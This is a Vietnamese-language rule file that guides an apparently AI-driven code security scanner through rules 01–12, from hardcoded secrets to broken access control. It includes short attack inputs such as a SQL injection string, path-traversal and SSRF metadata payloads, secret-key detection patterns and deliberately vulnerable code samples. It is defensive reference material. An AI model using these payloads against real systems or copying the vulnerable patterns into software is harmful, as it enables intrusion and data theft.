# Rule kinh điển — 21 rule generic (01–19, 21) + nguyên tắc rule 20 + cơ chế OTHER-CWE

> **Credits:** tanviet12/vbsec — rules/generic của skill vbs-scan-security (biến thể canonical) · MIT

File này chứa các rule rà soát bảo mật không phụ thuộc ngôn ngữ. Khi code thuộc TypeScript/JavaScript hoặc Python, đọc thêm overlay tương ứng (`rule-typescript.md`, `rule-python.md`) — overlay đè chi tiết chuyên sâu lên rule generic cùng mã.

**Thuật ngữ dùng trong file (giải thích lần đầu):**

- **Rule** = một luật rà soát cho một loại lỗ hổng, để model đọc và lý luận theo khi quét code.
- **Finding** = một phát hiện lỗi *có đường khai thác cụ thể* (kẻ tấn công đi từ đâu, qua code nào, lấy được gì). Không chỉ ra được đường khai thác thì không tạo finding — chỉ ghi **hardening note** (gợi ý phòng thủ cho chỗ chưa phải lỗi).
- **Sink** = điểm nguy hiểm trong code, nơi dữ liệu chạm vào thứ có thể gây hại (câu truy vấn SQL, lệnh hệ điều hành, hàm render HTML…).
- **Mức tin cậy dữ liệu L1–L4** (chi tiết ở `phuong-phap.md`): **L1** = dữ liệu người dùng gửi trực tiếp (body/query/param/cookie/file tải lên) — không tin cậy nhất; **L2** = dữ liệu đọc từ cơ sở dữ liệu/kho lưu trữ mà người dùng có thể đã ghi vào trước đó; **L3** = cấu hình, biến môi trường, danh sách cứng do lập trình viên kiểm soát; **L4** = dữ liệu đã xác thực (phiên đăng nhập, claim trong token đã kiểm chữ ký, hằng số tin cậy). Cùng một mẫu code nguy hiểm hay không tuỳ dữ liệu chảy vào là L1 hay L3/L4.
- **Mức nghiêm trọng mặc định** = mức cao nhất rule có thể đạt; từng rule nêu điều kiện hạ cấp. CRITICAL = chiếm quyền/chiếm máy/rò rỉ diện rộng; HIGH = khai thác được với hậu quả lớn; MEDIUM = cần điều kiện phụ hoặc hậu quả vừa.

**Kỷ luật chung khi áp rule:** không kết luận chỉ bằng khớp chuỗi (grep) — phải đọc hàm chứa sink, truy ngược nguồn dữ liệu tới L1–L4, kiểm tra lớp làm sạch/chặn đã có, rồi mới kết luận. Sanitizer (hàm làm sạch dữ liệu) viết sai vẫn là finding; lỗi lạ không ép vào rule gần giống — dùng cơ chế OTHER-CWE ở cuối file.

---

## Rule 01 — HARDCODED-SECRET — Secret ghi cứng trong code

- **Ý định:** Khoá API, mật khẩu cơ sở dữ liệu, token bị nhúng thẳng vào mã nguồn hoặc file cấu hình rồi commit lên Git — bot quét secret trên các kho công khai chạy 24/7, secret lộ vài giây đã có thể bị vét sạch tài khoản.
- **Mức nghiêm trọng mặc định:** CRITICAL khi secret là thật (đang dùng cho môi trường chạy thật) và nằm trong file đã commit hoặc sắp commit — kể cả file `.env`, `config.yaml`, `settings.py` nếu file đó không nằm trong `.gitignore`. Hạ xuống HIGH/không flag khi: giá trị là placeholder rõ ràng trong file mẫu (`YOUR_API_KEY_HERE`, `xxxx`, `changeme`), khoá test đã xoay (rotate — thu hồi khoá cũ, cấp khoá mới) hoặc hết hạn, fixture test chỉ chạy local.
- **Dấu hiệu nhận biết:**
  - Tiền tố khoá thật của các dịch vụ phổ biến: `sk_live_` (Stripe bản thật; `sk_test_` là bản test — cảnh báo nhẹ hơn), `AKIA` + 16 ký tự (AWS), `ghp_`/`gho_` (GitHub), `xoxb-`/`xoxp-` (Slack), `sk-ant-` (Anthropic), `sk-` + 48 ký tự (OpenAI), `AIza` + 35 ký tự (Google), `hf_` (HuggingFace).
  - Mẫu gán biến: tên biến chứa `api_key|secret|password|token|private_key` gán chuỗi dài ≥ 16 ký tự có entropy cao (trông ngẫu nhiên, không phải chữ đọc được).
  - Chuỗi kết nối chứa mật khẩu trần, ví dụ `DATABASE_URL=postgres://admin:MatKhauThat@db:5432/prod` trong `docker-compose.yml` đã commit.
  - File `.env`/`credentials` tồn tại trong repo mà `.gitignore` không chứa chúng.
- **Kiểm chứng đường khai thác:**
  1. Kiểm `.gitignore` có bao file chứa secret không; chạy `git log --all --full-history -- <file>` xem file từng vào lịch sử commit chưa (đã commit = coi như đã lộ, dù sau đó xoá file).
  2. Phân biệt placeholder với khoá thật: khoá thật có tiền tố live, độ dài lớn, entropy cao; placeholder thường là chữ người đọc hiểu được.
  3. Truy vết nơi secret được dùng: có bị ghi ra log/response/lỗi không (chéo Rule 17).
- **Xử lý gợi ý:** xoay khoá ngay nếu đã commit (xoá file không đủ — lịch sử Git còn giữ); chuyển sang biến môi trường hoặc trình quản lý secret; đưa `.env` vào `.gitignore`; dọn lịch sử Git chỉ khi thật cần và có phối hợp cả nhóm.

## Rule 02 — SQL-INJECTION — Tiêm nhiễm SQL

- **Ý định:** Dữ liệu người dùng (L1) được ghép thẳng vào câu SQL bằng nối chuỗi/f-string/template thay vì truyền tham số riêng — kẻ tấn công gửi `' OR 1=1--` để đổ toàn bộ cơ sở dữ liệu, xoá bảng, leo quyền admin.
- **Mức nghiêm trọng mặc định:** CRITICAL khi L1 ghép vào câu SQL không tham số hoá, nhất là endpoint không cần đăng nhập. Hạ HIGH khi: dữ liệu truy ngược được về L3/L4 (danh sách cứng, enum, biến môi trường), có whitelist/regex kiểm trước, hoặc endpoint chỉ admin gọi được (vẫn nguy hiểm vì người trong/leo quyền).
- **Dấu hiệu nhận biết:**
  - Gọi `execute/query/raw/exec` với chuỗi được xây bằng `+`, `%`, f-string, `.format()`, template literal `` `... ${...}` ``.
  - Python: `execute(f"...{`, `text(f"`, `.raw(f"`. Node: `.query(\`...${`, `sequelize.query(\`...${`. PHP: `mysqli_query(... $_GET ...)`, `->query("... $var")`. Go: `db.Query(fmt.Sprintf(...))`.
  - Điểm mù kinh điển: tên cột/hướng sắp xếp `ORDER BY` không tham số hoá được nên bị ghép trực tiếp.
- **Kiểm chứng đường khai thác:**
  1. Đọc trọn hàm chứa lời gọi truy vấn; xác định từng biến trong câu SQL đến từ đâu.
  2. Truy ngược: biến là tham số của route handler → L1; đọc từ DB rồi nhét lại vào truy vấn khác → L2 (vẫn rủi ro — SQLi lưu trữ); hằng số cứng → L3, an toàn.
  3. Kiểm lớp bảo vệ: có truyền tham số riêng (`?`, `$1`, `:name`, `%s` + tuple) không; có escape thủ công không (escape thủ công vẫn đáng ngờ).
  4. Chỉ kết luận finding khi L1 (hoặc L2 do người dùng ghi) chảy vào sink mà không tham số hoá/không whitelist.
- **Ví dụ mẫu lỗi (Python):**

```python
username = request.form["username"]  # L1
cursor.execute(f"SELECT * FROM users WHERE username='{username}'")
```

- **Dạng an toàn (không flag):** `cursor.execute("... WHERE id=%s", (user_id,))`; hoặc ghép tên cột đã qua whitelist enum (`if sort not in {"name","created_at"}: abort(400)` trước khi ghép vào `ORDER BY`).
- **Xử lý gợi ý:** dùng truy vấn tham số hoá/prepared statement hoặc ORM có binding; phần không bind được (tên bảng/cột, hướng sắp xếp) thì whitelist enum; tài khoản DB chỉ cấp quyền tối thiểu.

## Rule 03 — XSS — Tiêm mã script vào trang (Cross-Site Scripting)

- **Ý định:** Dữ liệu người dùng được đưa thẳng vào HTML/DOM mà không escape (mã hoá các ký tự đặc biệt như `<`, `>` thành dạng vô hại) — kẻ tấn công chèn script để đánh cắp cookie phiên/token, giả form đăng nhập, ghi lại phím gõ trên trình duyệt nạn nhân.
- **Mức nghiêm trọng mặc định:** HIGH; dạng lưu trữ (stored — dữ liệu lưu vào DB rồi hiển thị cho người khác, ví dụ bình luận) nguy hiểm hơn dạng phản chiếu (reflected — chỉ lừa nạn nhân bấm link). Hạ MEDIUM khi: chỉ reflected và cần dụ bấm link, đã có CSP nghiêm ngặt (Content-Security-Policy — header giới hạn nguồn script được chạy) chặn script inline, hoặc app chỉ chạy trong webview nội bộ.
- **Dấu hiệu nhận biết:**
  - Sink render HTML thô: `innerHTML`, `outerHTML`, `document.write`, `insertAdjacentHTML`; React `dangerouslySetInnerHTML`; Vue `v-html`; Angular `[innerHTML]`, `bypassSecurityTrust*`; template `{{{ }}}` (Handlebars ba ngoặc), `|safe` (Jinja), `|raw`, `Html.Raw`, `<%-` (EJS thô).
  - Gán URL từ người dùng vào `href` mà không kiểm scheme — `javascript:` cũng là đường XSS.
  - Framework mặc định tự escape (React `{var}`, Jinja `{{ var }}`) thì an toàn — chỉ các "cửa thoát" render thô ở trên mới nguy.
- **Kiểm chứng đường khai thác:**
  1. Đọc hàm chứa sink; dữ liệu render ra đến từ đâu: request trực tiếp → L1; từ DB nhưng do người dùng khác nhập → L1 stored; cấu hình admin cứng → L3, an toàn.
  2. Kiểm có sanitizer ở giữa không: `DOMPurify.sanitize()`, `bleach.clean()`, `sanitize-html` — và cấu hình của nó có cho phép thẻ/thuộc tính nguy hiểm không.
  3. Kiểm cookie phiên có `HttpOnly` không (có thì XSS không đọc được cookie — giảm hậu quả nhưng không xoá lỗi).
- **Ví dụ mẫu lỗi (React):**

```jsx
// comment.body do người dùng khác nhập — L1 stored
<div dangerouslySetInnerHTML={{ __html: comment.body }} />
```

- **Xử lý gợi ý:** mặc định dùng cơ chế escape của framework, tránh sink thô; buộc phải render HTML thì qua sanitizer dạng whitelist thẻ; kiểm scheme URL (`http:`, `https:`, `mailto:`); đặt CSP và cookie `HttpOnly` + `SameSite` làm phòng thủ nhiều lớp.

---

## Rule 04 — IDOR — Truy cập đối tượng của người khác qua id trần

- **Ý định:** Endpoint nhận `id` từ người dùng rồi trả về/sửa bản ghi mà không kiểm bản ghi đó thuộc về ai — chỉ cần đổi số trên URL (`/api/orders/123` → `/124`) là đọc đơn hàng, hoá đơn, hồ sơ của người khác.
- **Mức nghiêm trọng mặc định:** HIGH khi endpoint truy vấn chỉ bằng id, không kèm điều kiện chủ sở hữu, và bản ghi là dữ liệu cá nhân/đơn hàng/file/hồ sơ. Hạ MEDIUM khi: tài nguyên vốn công khai (bài viết đã xuất bản, catalog), id là UUID v4 khó đoán (vẫn rủi ro nếu UUID rò từ nơi khác), hoặc endpoint chỉ admin gọi được.
- **Dấu hiệu nhận biết:**
  - Route có `:id`/`<id>`/`{id}`; truy vấn kiểu `findById(req.params.id)`, `Model.objects.get(id=...)`, `SELECT ... WHERE id=?` — không thấy `user_id`/`owner_id` của người gọi trong điều kiện.
  - Có middleware đăng nhập nhưng handler không dùng `req.user`/`current_user` khi truy vấn — đăng nhập rồi vẫn xem được của người khác.
- **Kiểm chứng đường khai thác:**
  1. Đọc trọn handler: truy vấn có lọc theo chủ sở hữu (`WHERE id=? AND user_id=?`, `.filter(owner=request.user)`) hoặc qua lớp policy/ACL (phân quyền theo đối tượng) không.
  2. Nhấn mạnh: chỉ có middleware "đã đăng nhập" là **không đủ** — IDOR xảy ra chính xác khi đã đăng nhập mà thiếu kiểm sở hữu từng bản ghi.
  3. Xác định dữ liệu trả về có nhạy cảm không; thao tác ghi (PATCH/DELETE theo id) thiếu kiểm sở hữu còn nặng hơn thao tác đọc.
- **Ví dụ mẫu lỗi (Express):**

```javascript
app.get("/api/orders/:id", requireAuth, async (req, res) => {
  const order = await Order.findById(req.params.id); // không kiểm chủ sở hữu
  res.json(order);
});
```

- **Dạng an toàn:** `Order.findOne({ _id: req.params.id, userId: req.user.id })` và trả 404 (không phải 403) khi không khớp — tránh lộ thông tin "bản ghi tồn tại".
- **Xử lý gợi ý:** luôn lọc theo chủ sở hữu ngay trong truy vấn; tách kiểm tra bằng test hai tài khoản (A tạo dữ liệu, B thử truy cập bằng id — phải bị từ chối) cho mọi endpoint theo id. Phân biệt với Rule 25 (cách ly tenant): IDOR là thiếu kiểm sở hữu ở mức người dùng trong cùng một tenant.

## Rule 05 — SLOPSQUATTING — Tên gói thư viện do AI bịa

- **Ý định:** Code do AI sinh ra hay "bịa" tên gói thư viện nghe hợp lý nhưng không tồn tại (hoặc viết sai chính tả gói nổi tiếng); kẻ tấn công đăng ký trước những tên đó kèm mã độc — chỉ cần cài đặt là mã độc chạy (script hậu cài đặt đọc trộm khoá AWS, khoá SSH, biến môi trường).
- **Mức nghiêm trọng mặc định:** CRITICAL khi tên gói trong khai báo phụ thuộc/import gần giống gói nổi tiếng nhưng sai chính tả, có hậu tố lạ, hoặc chứa ký tự nhìn giống nhau — và dự án chưa cài/chưa khoá phiên bản. Hạ MEDIUM khi gói lạ nhưng đã cài chạy ổn định, thuộc scope của tổ chức đáng tin (`@aws-sdk/*`, `@nestjs/*`…), hoặc đã ghim phiên bản trong lock file đã commit.
- **Dấu hiệu nhận biết:**
  - Tên lệch ≤ 2 ký tự so với gói nổi tiếng: `requets`, `lodahs`, `expresss`, `mongose` (so với `requests`, `lodash`, `express`, `mongoose`).
  - Hậu tố mồi: `-js`, `-py`, `-pro`, `-utils`, `-helpers`, `-core` mà không nguồn uy tín nào nhắc tới.
  - Ký tự lookalike: `l`↔`I`↔`1`, `0`↔`O`; phiên bản `0.0.1`; gói mới đăng < 30 ngày, lượt tải/tuần rất thấp, không có repo mã nguồn.
- **Kiểm chứng đường khai thác:**
  1. Thu thập mọi import + khai báo phụ thuộc (`package.json`, `requirements.txt`, `pyproject.toml`, `composer.json`…); loại thư viện chuẩn của ngôn ngữ và import tương đối (`./`, `../`).
  2. Đối chiếu từng tên lạ với gói nổi tiếng gần nhất và các dấu hiệu ở trên.
  3. Kiểm lock file đã chứa gói đó chưa. Việc xác minh cuối (gói có tồn tại thật không, ai phát hành, lượt tải bao nhiêu) cần tra cứu registry — rà soát viên **cảnh báo cho người dùng kiểm trước khi cài**, không tự kết luận gói là mã độc nếu chưa có bằng chứng.
- **Xử lý gợi ý:** trước khi cài bất kỳ gói nào do AI gợi ý, kiểm tra nhà phát hành/repo/lượt tải trên registry; commit lock file bắt buộc; cân nhắc cài với `--ignore-scripts` rồi kiểm tra sau; nếu đã lỡ cài gói khả nghi: gỡ ngay, xoá thư mục thư viện + lock file cài lại từ đầu, và coi máy như đã bị xâm nhập (xoay các khoá AWS/GitHub/SSH).

## Rule 06 — BRUTE-FORCE — Không giới hạn lần thử đăng nhập/OTP/mã

- **Ý định:** Endpoint đăng nhập, đăng ký, quên mật khẩu, xác thực OTP, kiểm mã ưu đãi không có trần số lần thử — kẻ tấn công chạy script vét cạn: OTP 6 chữ số chỉ có 1 triệu tổ hợp, thử hết trong vài phút là qua được lớp xác thực thứ hai.
- **Mức nghiêm trọng mặc định:** MEDIUM cho endpoint auth thông thường thiếu giới hạn lần thử. Lên HIGH khi cộng thêm một yếu tố: OTP/mã 4–6 ký tự không có khoá sau N lần sai và không hết hạn; mã coupon/invite không gian nhỏ vét cạn được; endpoint đăng nhập của khu vực admin hoặc nơi đăng nhập xong là có quyền ghi tiền/đổi vai trò; đăng nhập không giới hạn + không MFA (xác thực hai lớp) + chính sách mật khẩu yếu. Xuống LOW khi endpoint chỉ tới được qua VPN/danh sách IP cho phép, hoặc đã có khoá theo tài khoản lẫn theo IP ở tầng hạ tầng.
- **Dấu hiệu nhận biết:**
  - Route chứa `login|signup|register|reset|forgot|verify|otp|auth` mà toàn bộ middleware/handler không thấy rate limiter (giới hạn tần suất — `express-rate-limit`, `flask-limiter`, `@Throttle` của NestJS, `throttle:` của Laravel…) — nhớ kiểm cả middleware toàn cục ở file khởi động và giới hạn ở reverse proxy (nginx/Cloudflare).
  - Luồng OTP: mã ngắn, không có biến đếm lần thử (`attempts`), không có thời hạn sống (TTL), mã cũ không bị huỷ khi sinh mã mới.
  - Endpoint kiểm coupon theo mã mà không giới hạn — vét cạn theo từng mã.
- **Kiểm chứng đường khai thác:**
  1. Liệt kê endpoint nhạy cảm; đọc cả file khởi động app để tìm limiter toàn cục trước khi kết luận "thiếu".
  2. Với OTP: đếm không gian mã (số ký tự × loại ký tự), kiểm TTL và cơ chế khoá/đếm lần sai trong DB/Redis.
  3. Ước lượng cụ thể: với tốc độ gọi thực tế, vét cạn mất bao lâu — không trả lời được con số thì hạ mức.
- **Dạng an toàn:** limiter riêng cho route auth (ví dụ 5 lần/15 phút/IP), OTP có đếm lần thử + khoá sau 5 lần sai + TTL 5–10 phút + huỷ mã sau khi dùng.
- **Xử lý gợi ý:** gắn rate limit theo IP **và** theo tài khoản cho endpoint auth; CAPTCHA sau N lần sai (chỉ khoá theo IP, tránh khoá tài khoản nạn nhân gây từ chối dịch vụ); giới hạn ở tầng edge (Cloudflare/WAF/nginx) làm lớp ngoài. Phân biệt Rule 18: rule này nhắm vào *đoán mật khẩu/mã ở cổng đăng nhập*; Rule 18 nhắm vào endpoint *tốn tiền/spam* không phải login.

---

## Rule 07 — MASS-ASSIGNMENT — Gán hàng loạt trường từ input vào model

- **Ý định:** Endpoint nhận body rồi đổ nguyên xi vào bản ghi/model không lọc trường — kẻ tấn công thêm `is_admin: true`, `role: "admin"`, `balance: 999999`, `email_verified: true` vào JSON là tự nâng quyền, đổi số dư, đổi chủ sở hữu.
- **Mức nghiêm trọng mặc định:** CRITICAL khi body chảy thẳng vào model không whitelist, model có trường nhạy cảm (`is_admin`, `role`, `permissions`, `user_id`, `owner_id`, `balance`, `verified`, `is_staff`, `is_superuser`), và endpoint người dùng thường gọi được. Hạ HIGH khi endpoint chỉ admin gọi, hoặc model hiện không có trường nguy hiểm (vẫn nên whitelist vì model sẽ lớn lên).
- **Dấu hiệu nhận biết:**
  - Node: `Object.assign(model, req.body)`, `{...req.body}`, `new Model(req.body)`, `.create(req.body)`, `findByIdAndUpdate(id, req.body)`.
  - Python: `Model(**request.json)`, `.objects.create(**request.data)`, vòng lặp `setattr(obj, k, v)` trên toàn bộ dict request.
  - Rails thiếu `permit(...)`; Laravel thiếu `$fillable`/`$guarded`; Django form/serializer thiếu danh sách `fields` tường minh.
  - Endpoint PATCH/PUT nguy hiểm hơn POST vì sửa bản ghi có sẵn.
- **Kiểm chứng đường khai thác:**
  1. Đọc schema/model của đối tượng bị gán: liệt kê trường nhạy cảm thật sự tồn tại.
  2. Kiểm cơ chế lọc đã có: `pick(body, [...])`, DTO/schema validation (Pydantic, Zod, class-validator với `whitelist: true`), strong params, `$fillable`.
  3. Truy vết cả đường gián tiếp: biến trung gian vẫn là nguyên body chưa lọc thì vẫn tính.
- **Ví dụ mẫu lỗi (Express + Mongoose):**

```javascript
app.patch("/api/users/me", requireAuth, async (req, res) => {
  const user = await User.findById(req.user.id);
  Object.assign(user, req.body); // gửi thêm {"isAdmin": true} là leo quyền
  await user.save();
});
```

- **Xử lý gợi ý:** whitelist trường được phép (danh sách cho phép, không phải danh sách cấm); dùng DTO/schema để parse body; tách hẳn endpoint đổi vai trò/quyền sang route admin riêng; ghi log khi trường nhạy cảm thay đổi.

## Rule 08 — INSECURE-DESERIALIZATION — Giải mã dữ liệu không tin cậy thành đối tượng sống

- **Ý định:** Các cơ chế giải mã (deserialize — biến dữ liệu thô thành đối tượng trong bộ nhớ) như `pickle`, `yaml.load` không an toàn, `unserialize` có thể *chạy mã tùy ý ngay trong lúc giải mã* — dữ liệu người dùng kiểm soát đi qua chúng là thực thi mã từ xa (RCE) thẳng, không cần leo thang thêm.
- **Mức nghiêm trọng mặc định:** CRITICAL khi dữ liệu L1 (body, cookie, file tải lên, payload hàng đợi) đi vào: `pickle.loads/load`, `marshal.loads`, `yaml.load` không có `Loader=SafeLoader`, `unserialize` (PHP), `ObjectInputStream` (Java), `BinaryFormatter` (.NET), `vm.runInNewContext`/`eval`/`exec` trên input. Hạ HIGH khi dữ liệu là L2 (đọc từ DB/cache mà người dùng ghi gián tiếp được) hoặc pickle chỉ dùng nội bộ giữa các dịch vụ qua cache không lộ ra ngoài (vẫn rủi ro nếu cache bị xâm nhập).
- **Dấu hiệu nhận biết:**
  - Python: `pickle.loads?(`, `cPickle`, `marshal.loads`, `yaml.load(` không kèm `safe_`, `shelve.open`, `eval(`/`exec(` ở đầu dòng.
  - PHP: `unserialize(`, `phar://`. Java: `ObjectInputStream`, `readObject`, `XMLDecoder`. .NET: `BinaryFormatter`, `SoapFormatter`, `NetDataContractSerializer`. Node: gói `node-serialize`, `vm.runInNewContext`, `new Function(req....)`.
- **Kiểm chứng đường khai thác:**
  1. Truy nguồn bytes đầu vào: từ cookie/request → L1, CRITICAL ngay; từ Redis → xem ai ghi được vào Redis (L2); từ file tĩnh commit trong repo → L3, chấp nhận được.
  2. Kiểm biến thể an toàn: `yaml.safe_load`/`SafeLoader` thì an toàn; `json.loads` và `ast.literal_eval` không thực thi mã — không flag.
  3. Kiểm có chữ ký HMAC kiểm trước khi giải mã không — có chữ ký đúng chuẩn thì giảm cấp mạnh.
- **Ví dụ mẫu lỗi (Python):**

```python
data = base64.b64decode(request.cookies["session"])
state = pickle.loads(data)  # cookie là L1 → RCE
```

- **Xử lý gợi ý:** đổi sang JSON cho mọi dữ liệu từ client; YAML luôn `safe_load`; PHP dùng `json_decode` hoặc `unserialize` với `allowed_classes=false`; nếu bắt buộc dùng pickle thì ký HMAC và kiểm chữ ký trước khi load; `eval/exec` trên input gần như không bao giờ có lý do hợp lệ — cần tính biểu thức thì dùng parser an toàn kiểu `ast.literal_eval`.

## Rule 09 — SSRF — Máy chủ bị lừa gọi tới địa chỉ nội bộ

- **Ý định:** Máy chủ gửi request tới URL do người dùng chỉ định (tính năng webhook, xem trước link, nhập từ URL, proxy ảnh…) — kẻ tấn công trỏ vào `http://169.254.169.254/...` để đọc thông tin xác thực đám mây (metadata service — dịch vụ nội bộ của nhà cung cấp cloud trả thông tin về chính máy chủ, gồm khoá truy cập tạm thời), hoặc vào dịch vụ nội bộ (`localhost:6379` Redis, admin panel) để đánh từ bên trong.
- **Mức nghiêm trọng mặc định:** HIGH khi URL từ L1 chảy vào HTTP client mà không kiểm host, đặc biệt khi app chạy trên cloud hoặc có dịch vụ nội bộ không yêu cầu đăng nhập. Hạ MEDIUM khi: chỉ kiểm scheme (`http/https`) mà chưa chặn IP nội bộ; app hoàn toàn cô lập (không metadata, không dịch vụ nội bộ); hoặc response không trả về cho người dùng (SSRF mù — vẫn quét cổng được qua chênh lệch thời gian phản hồi).
- **Dấu hiệu nhận biết:**
  - `fetch/axios/requests/curl/file_get_contents/HttpClient` nhận URL từ `req.body.url`, `req.query.url`, tham số callback; URL lưu trong DB nhưng do người dùng đăng ký (webhook URL) cũng là L1 dạng lưu trữ.
  - Scheme nguy hiểm không bị chặn: `file://`, `gopher://`, `dict://`, `ftp://`, `ldap://`; đích nhạy: `169.254.169.254`, `metadata.google.internal`, `127.0.0.1`, `localhost`.
- **Kiểm chứng đường khai thác:**
  1. Truy nguồn URL (kể cả vòng qua DB).
  2. Kiểm đủ bốn lớp: giới hạn scheme chỉ `http/https`; allowlist domain (mạnh nhất); phân giải DNS rồi kiểm IP đích không thuộc dải riêng/loopback/link-local (`127.0.0.0/8`, `10.0.0.0/8`, `172.16.0.0/12`, `192.168.0.0/16`, `169.254.0.0/16`, `::1`); kiểm lại sau mỗi redirect (302 có thể nhảy vào nội bộ).
  3. Lưu ý DNS rebinding: lúc kiểm tra DNS trả IP công khai, lúc gọi thật lại trả IP nội bộ — kiểm IP xong phải dùng chính IP đó để gọi mới kín.
- **Ví dụ mẫu lỗi (Express):**

```javascript
app.post("/api/webhook/test", async (req, res) => {
  const r = await fetch(req.body.url); // L1 → SSRF
  res.json({ status: r.status, body: await r.text() });
});
```

- **Xử lý gợi ý:** allowlist domain khi biết trước đích hợp lệ; chặn scheme lạ và IP nội bộ sau phân giải DNS; không tự follow redirect hoặc kiểm lại từng bước nhảy; trên AWS bật IMDSv2 (bắt buộc token) để metadata khó bị đọc trộm.

---

## Rule 10 — PATH-TRAVERSAL — Thoát khỏi thư mục cho phép bằng đường dẫn

- **Ý định:** Code thao tác file với đường dẫn chứa dữ liệu người dùng — kẻ tấn công truyền `../../../../etc/passwd` hoặc đường dẫn tuyệt đối để đọc file hệ thống, đọc `.env`/khoá SSH, ghi đè cấu hình ngoài thư mục được phép.
- **Mức nghiêm trọng mặc định:** HIGH khi L1 đi vào API file (`open`, `fs.readFile`, `sendFile`, `file_get_contents`, `include`) mà không chuẩn hoá + kiểm tiền tố thư mục gốc; tên file tải lên giữ nguyên cũng thuộc diện này. Hạ MEDIUM khi đã có regex tên file chặt (`^[a-zA-Z0-9_-]+\.(jpg|png)$`), endpoint yêu cầu admin, hoặc quyền OS của tiến trình app vốn chỉ đọc được một thư mục (vẫn nên kiểm ở tầng app).
- **Dấu hiệu nhận biết:**
  - Ghép đường dẫn trực tiếp: `path.join(base, req.query.name)`, `open(f"./data/{filename}")`, `f.save("./uploads/" + f.filename)`.
  - PHP: `include/require/file_get_contents` với `$_GET/$_POST` — include theo input (LFI) có thể leo lên RCE qua log poisoning (ghi mã vào log rồi include file log).
  - Payload cần nghĩ tới khi kiểm: `../`, `..\` (Windows), mã hoá `%2e%2e%2f`, mã hoá hai lớp `%252e`, ký tự null `%00`.
- **Kiểm chứng đường khai thác:**
  1. Truy nguồn từng đoạn của đường dẫn cuối; tên file lưu trong DB do người dùng tải lên trước đó vẫn là L1 lưu trữ.
  2. Kiểm giảm nhẹ đúng chuẩn: chuẩn hoá đường dẫn tuyệt đối (`path.resolve`/`os.path.realpath`) rồi kiểm kết quả có bắt đầu bằng thư mục gốc + dấu phân cách không. Chỉ chặn chuỗi `..` là chưa đủ (lọt qua mã hoá/đường dẫn tuyệt đối).
  3. Trên Windows kiểm thêm ổ đĩa (`C:\`), tiền tố `\\?\`, luồng dữ liệu phụ `file.txt:hidden`.
- **Ví dụ mẫu lỗi (Express):**

```javascript
app.get("/download", (req, res) => {
  res.sendFile(path.join("/var/uploads", req.query.name));
});
// GET /download?name=../../etc/passwd
```

- **Dạng an toàn:** resolve + kiểm tiền tố như trên, hoặc whitelist regex tên file; file tải lên đổi tên thành UUID, giữ tên gốc riêng trong DB (chéo Rule 16).
- **Xử lý gợi ý:** chuẩn hoá + kiểm tiền tố thư mục gốc cho mọi đường dẫn có input; không bao giờ `include` file theo input (PHP dùng bảng ánh xạ trang hợp lệ); chạy app bằng tài khoản OS ít quyền.

## Rule 11 — CSRF — Giả mạo request bằng phiên đăng nhập của nạn nhân

- **Ý định:** Trình duyệt tự gửi cookie phiên kèm mọi request tới domain — nếu endpoint thay đổi dữ liệu (POST/PUT/DELETE) dùng cookie để xác thực mà không có CSRF token (mã bí mật gắn vào form/request thật, trang giả không biết để gửi kèm), kẻ tấn công đặt form tự gửi trên trang độc; nạn nhân đang đăng nhập mà ghé qua là request chạy với quyền của nạn nhân (đổi mật khẩu, chuyển tiền, xoá tài khoản).
- **Mức nghiêm trọng mặc định:** HIGH khi đủ cả hai: (1) xác thực bằng cookie phiên và cookie không có `SameSite=Lax/Strict` hiệu lực; (2) endpoint thay đổi dữ liệu nhạy cảm không có CSRF token/kiểm tra Origin. MEDIUM là mặc định khi hành động ít nhạy cảm (đổi tên hiển thị, avatar, bình luận) hoặc chỉ thiếu ở vài endpoint/có kiểm Origin một phần. **Không flag** khi: API thuần token trong header `Authorization` (trình duyệt không tự gửi header này — miễn nhiễm CSRF), endpoint chỉ GET không đổi trạng thái, framework bật sẵn bảo vệ CSRF và dev không tắt (Django/Rails/Laravel mặc định).
- **Dấu hiệu nhận biết:**
  - Dùng session cookie (`express-session`, `request.session`, `session_start()`) mà không thấy middleware CSRF (`csurf`, `csrf-csrf`, `VerifyCsrfToken`…).
  - Dấu hiệu tắt bảo vệ: `@csrf_exempt` (Django), `skip_before_action :verify_authenticity_token` (Rails), danh sách `$except` (Laravel).
  - Cookie đặt `SameSite=None` mà không có CSRF token.
- **Kiểm chứng đường khai thác:**
  1. Xác định cơ chế xác thực trước: cookie hay header token. Header token → dừng, không flag.
  2. Liệt kê route thay đổi trạng thái; đối chiếu từng route có token/kiểm Origin/double-submit cookie (cookie chứa token, JS đọc và gửi lại qua header — trang cross-site không đọc được cookie nên không giả được) không.
  3. Kiểm thuộc tính cookie thực tế: `SameSite`, `HttpOnly`, `Secure`.
- **Ví dụ mẫu lỗi (Django):**

```python
@csrf_exempt
def change_email(request):
    request.user.email = request.POST["email"]
    request.user.save()
```

- **Xử lý gợi ý:** bật middleware CSRF của framework và không exempt bừa (webhook cần exempt thì thay bằng kiểm chữ ký); đặt cookie `SameSite=Lax` (hoặc `Strict` cho thao tác nhạy cảm) + `HttpOnly` + `Secure`; kiểm `Origin`/`Referer` ở endpoint nhạy cảm; header tuỳ chỉnh bắt buộc (ví dụ `X-Requested-With`) cũng chặn được form cross-site vì form thường không gắn được header này.

## Rule 12 — BROKEN-ACCESS-CONTROL — Thiếu kiểm quyền trên endpoint

- **Ý định:** Endpoint nhạy cảm không kiểm đăng nhập/vai trò — giao diện giấu nút "Admin" nhưng API vẫn mở; ai biết URL cũng gọi trực tiếp được để xoá người dùng, đọc dữ liệu người khác, đổi vai trò.
- **Mức nghiêm trọng mặc định:** CRITICAL khi endpoint nhạy cảm (admin, xoá/sửa dữ liệu người khác, ghi tiền) không có kiểm quyền, hoặc quyết định quyền dựa trên dữ liệu L1 (ví dụ tin `req.body.isAdmin`). HIGH khi endpoint chỉ đọc dữ liệu ít nhạy cảm, đã có đăng nhập nhưng thiếu kiểm vai trò, hoặc API nội bộ có cô lập mạng.
- **Khi nào KHÔNG tạo finding — chỉ ghi hardening note (phần quan trọng nhất của rule):**
  - "Endpoint không có auth" tự nó chưa phải lỗ hổng. Chỉ tạo finding khi có một trong hai bằng chứng: **(1)** repo *có* cơ chế auth dùng ở route khác mà route này bị bỏ sót (gồm cả middleware đặt sai chỗ — gắn sau khi đã khai báo route, `before_action` có `except`, group auth không bao hết route); **(2)** bản chất endpoint đòi hỏi quyền (admin, xoá/sửa dữ liệu người khác, ghi tiền, đọc dữ liệu cá nhân của người khác, đổi vai trò) kể cả khi repo chưa có auth nào.
  - Repo không có cơ chế auth nào và endpoint chỉ đọc dữ liệu công khai (tìm sản phẩm, xem bài viết, health check) → ghi **một** hardening note chung cho cả repo, không tạo finding từng endpoint.
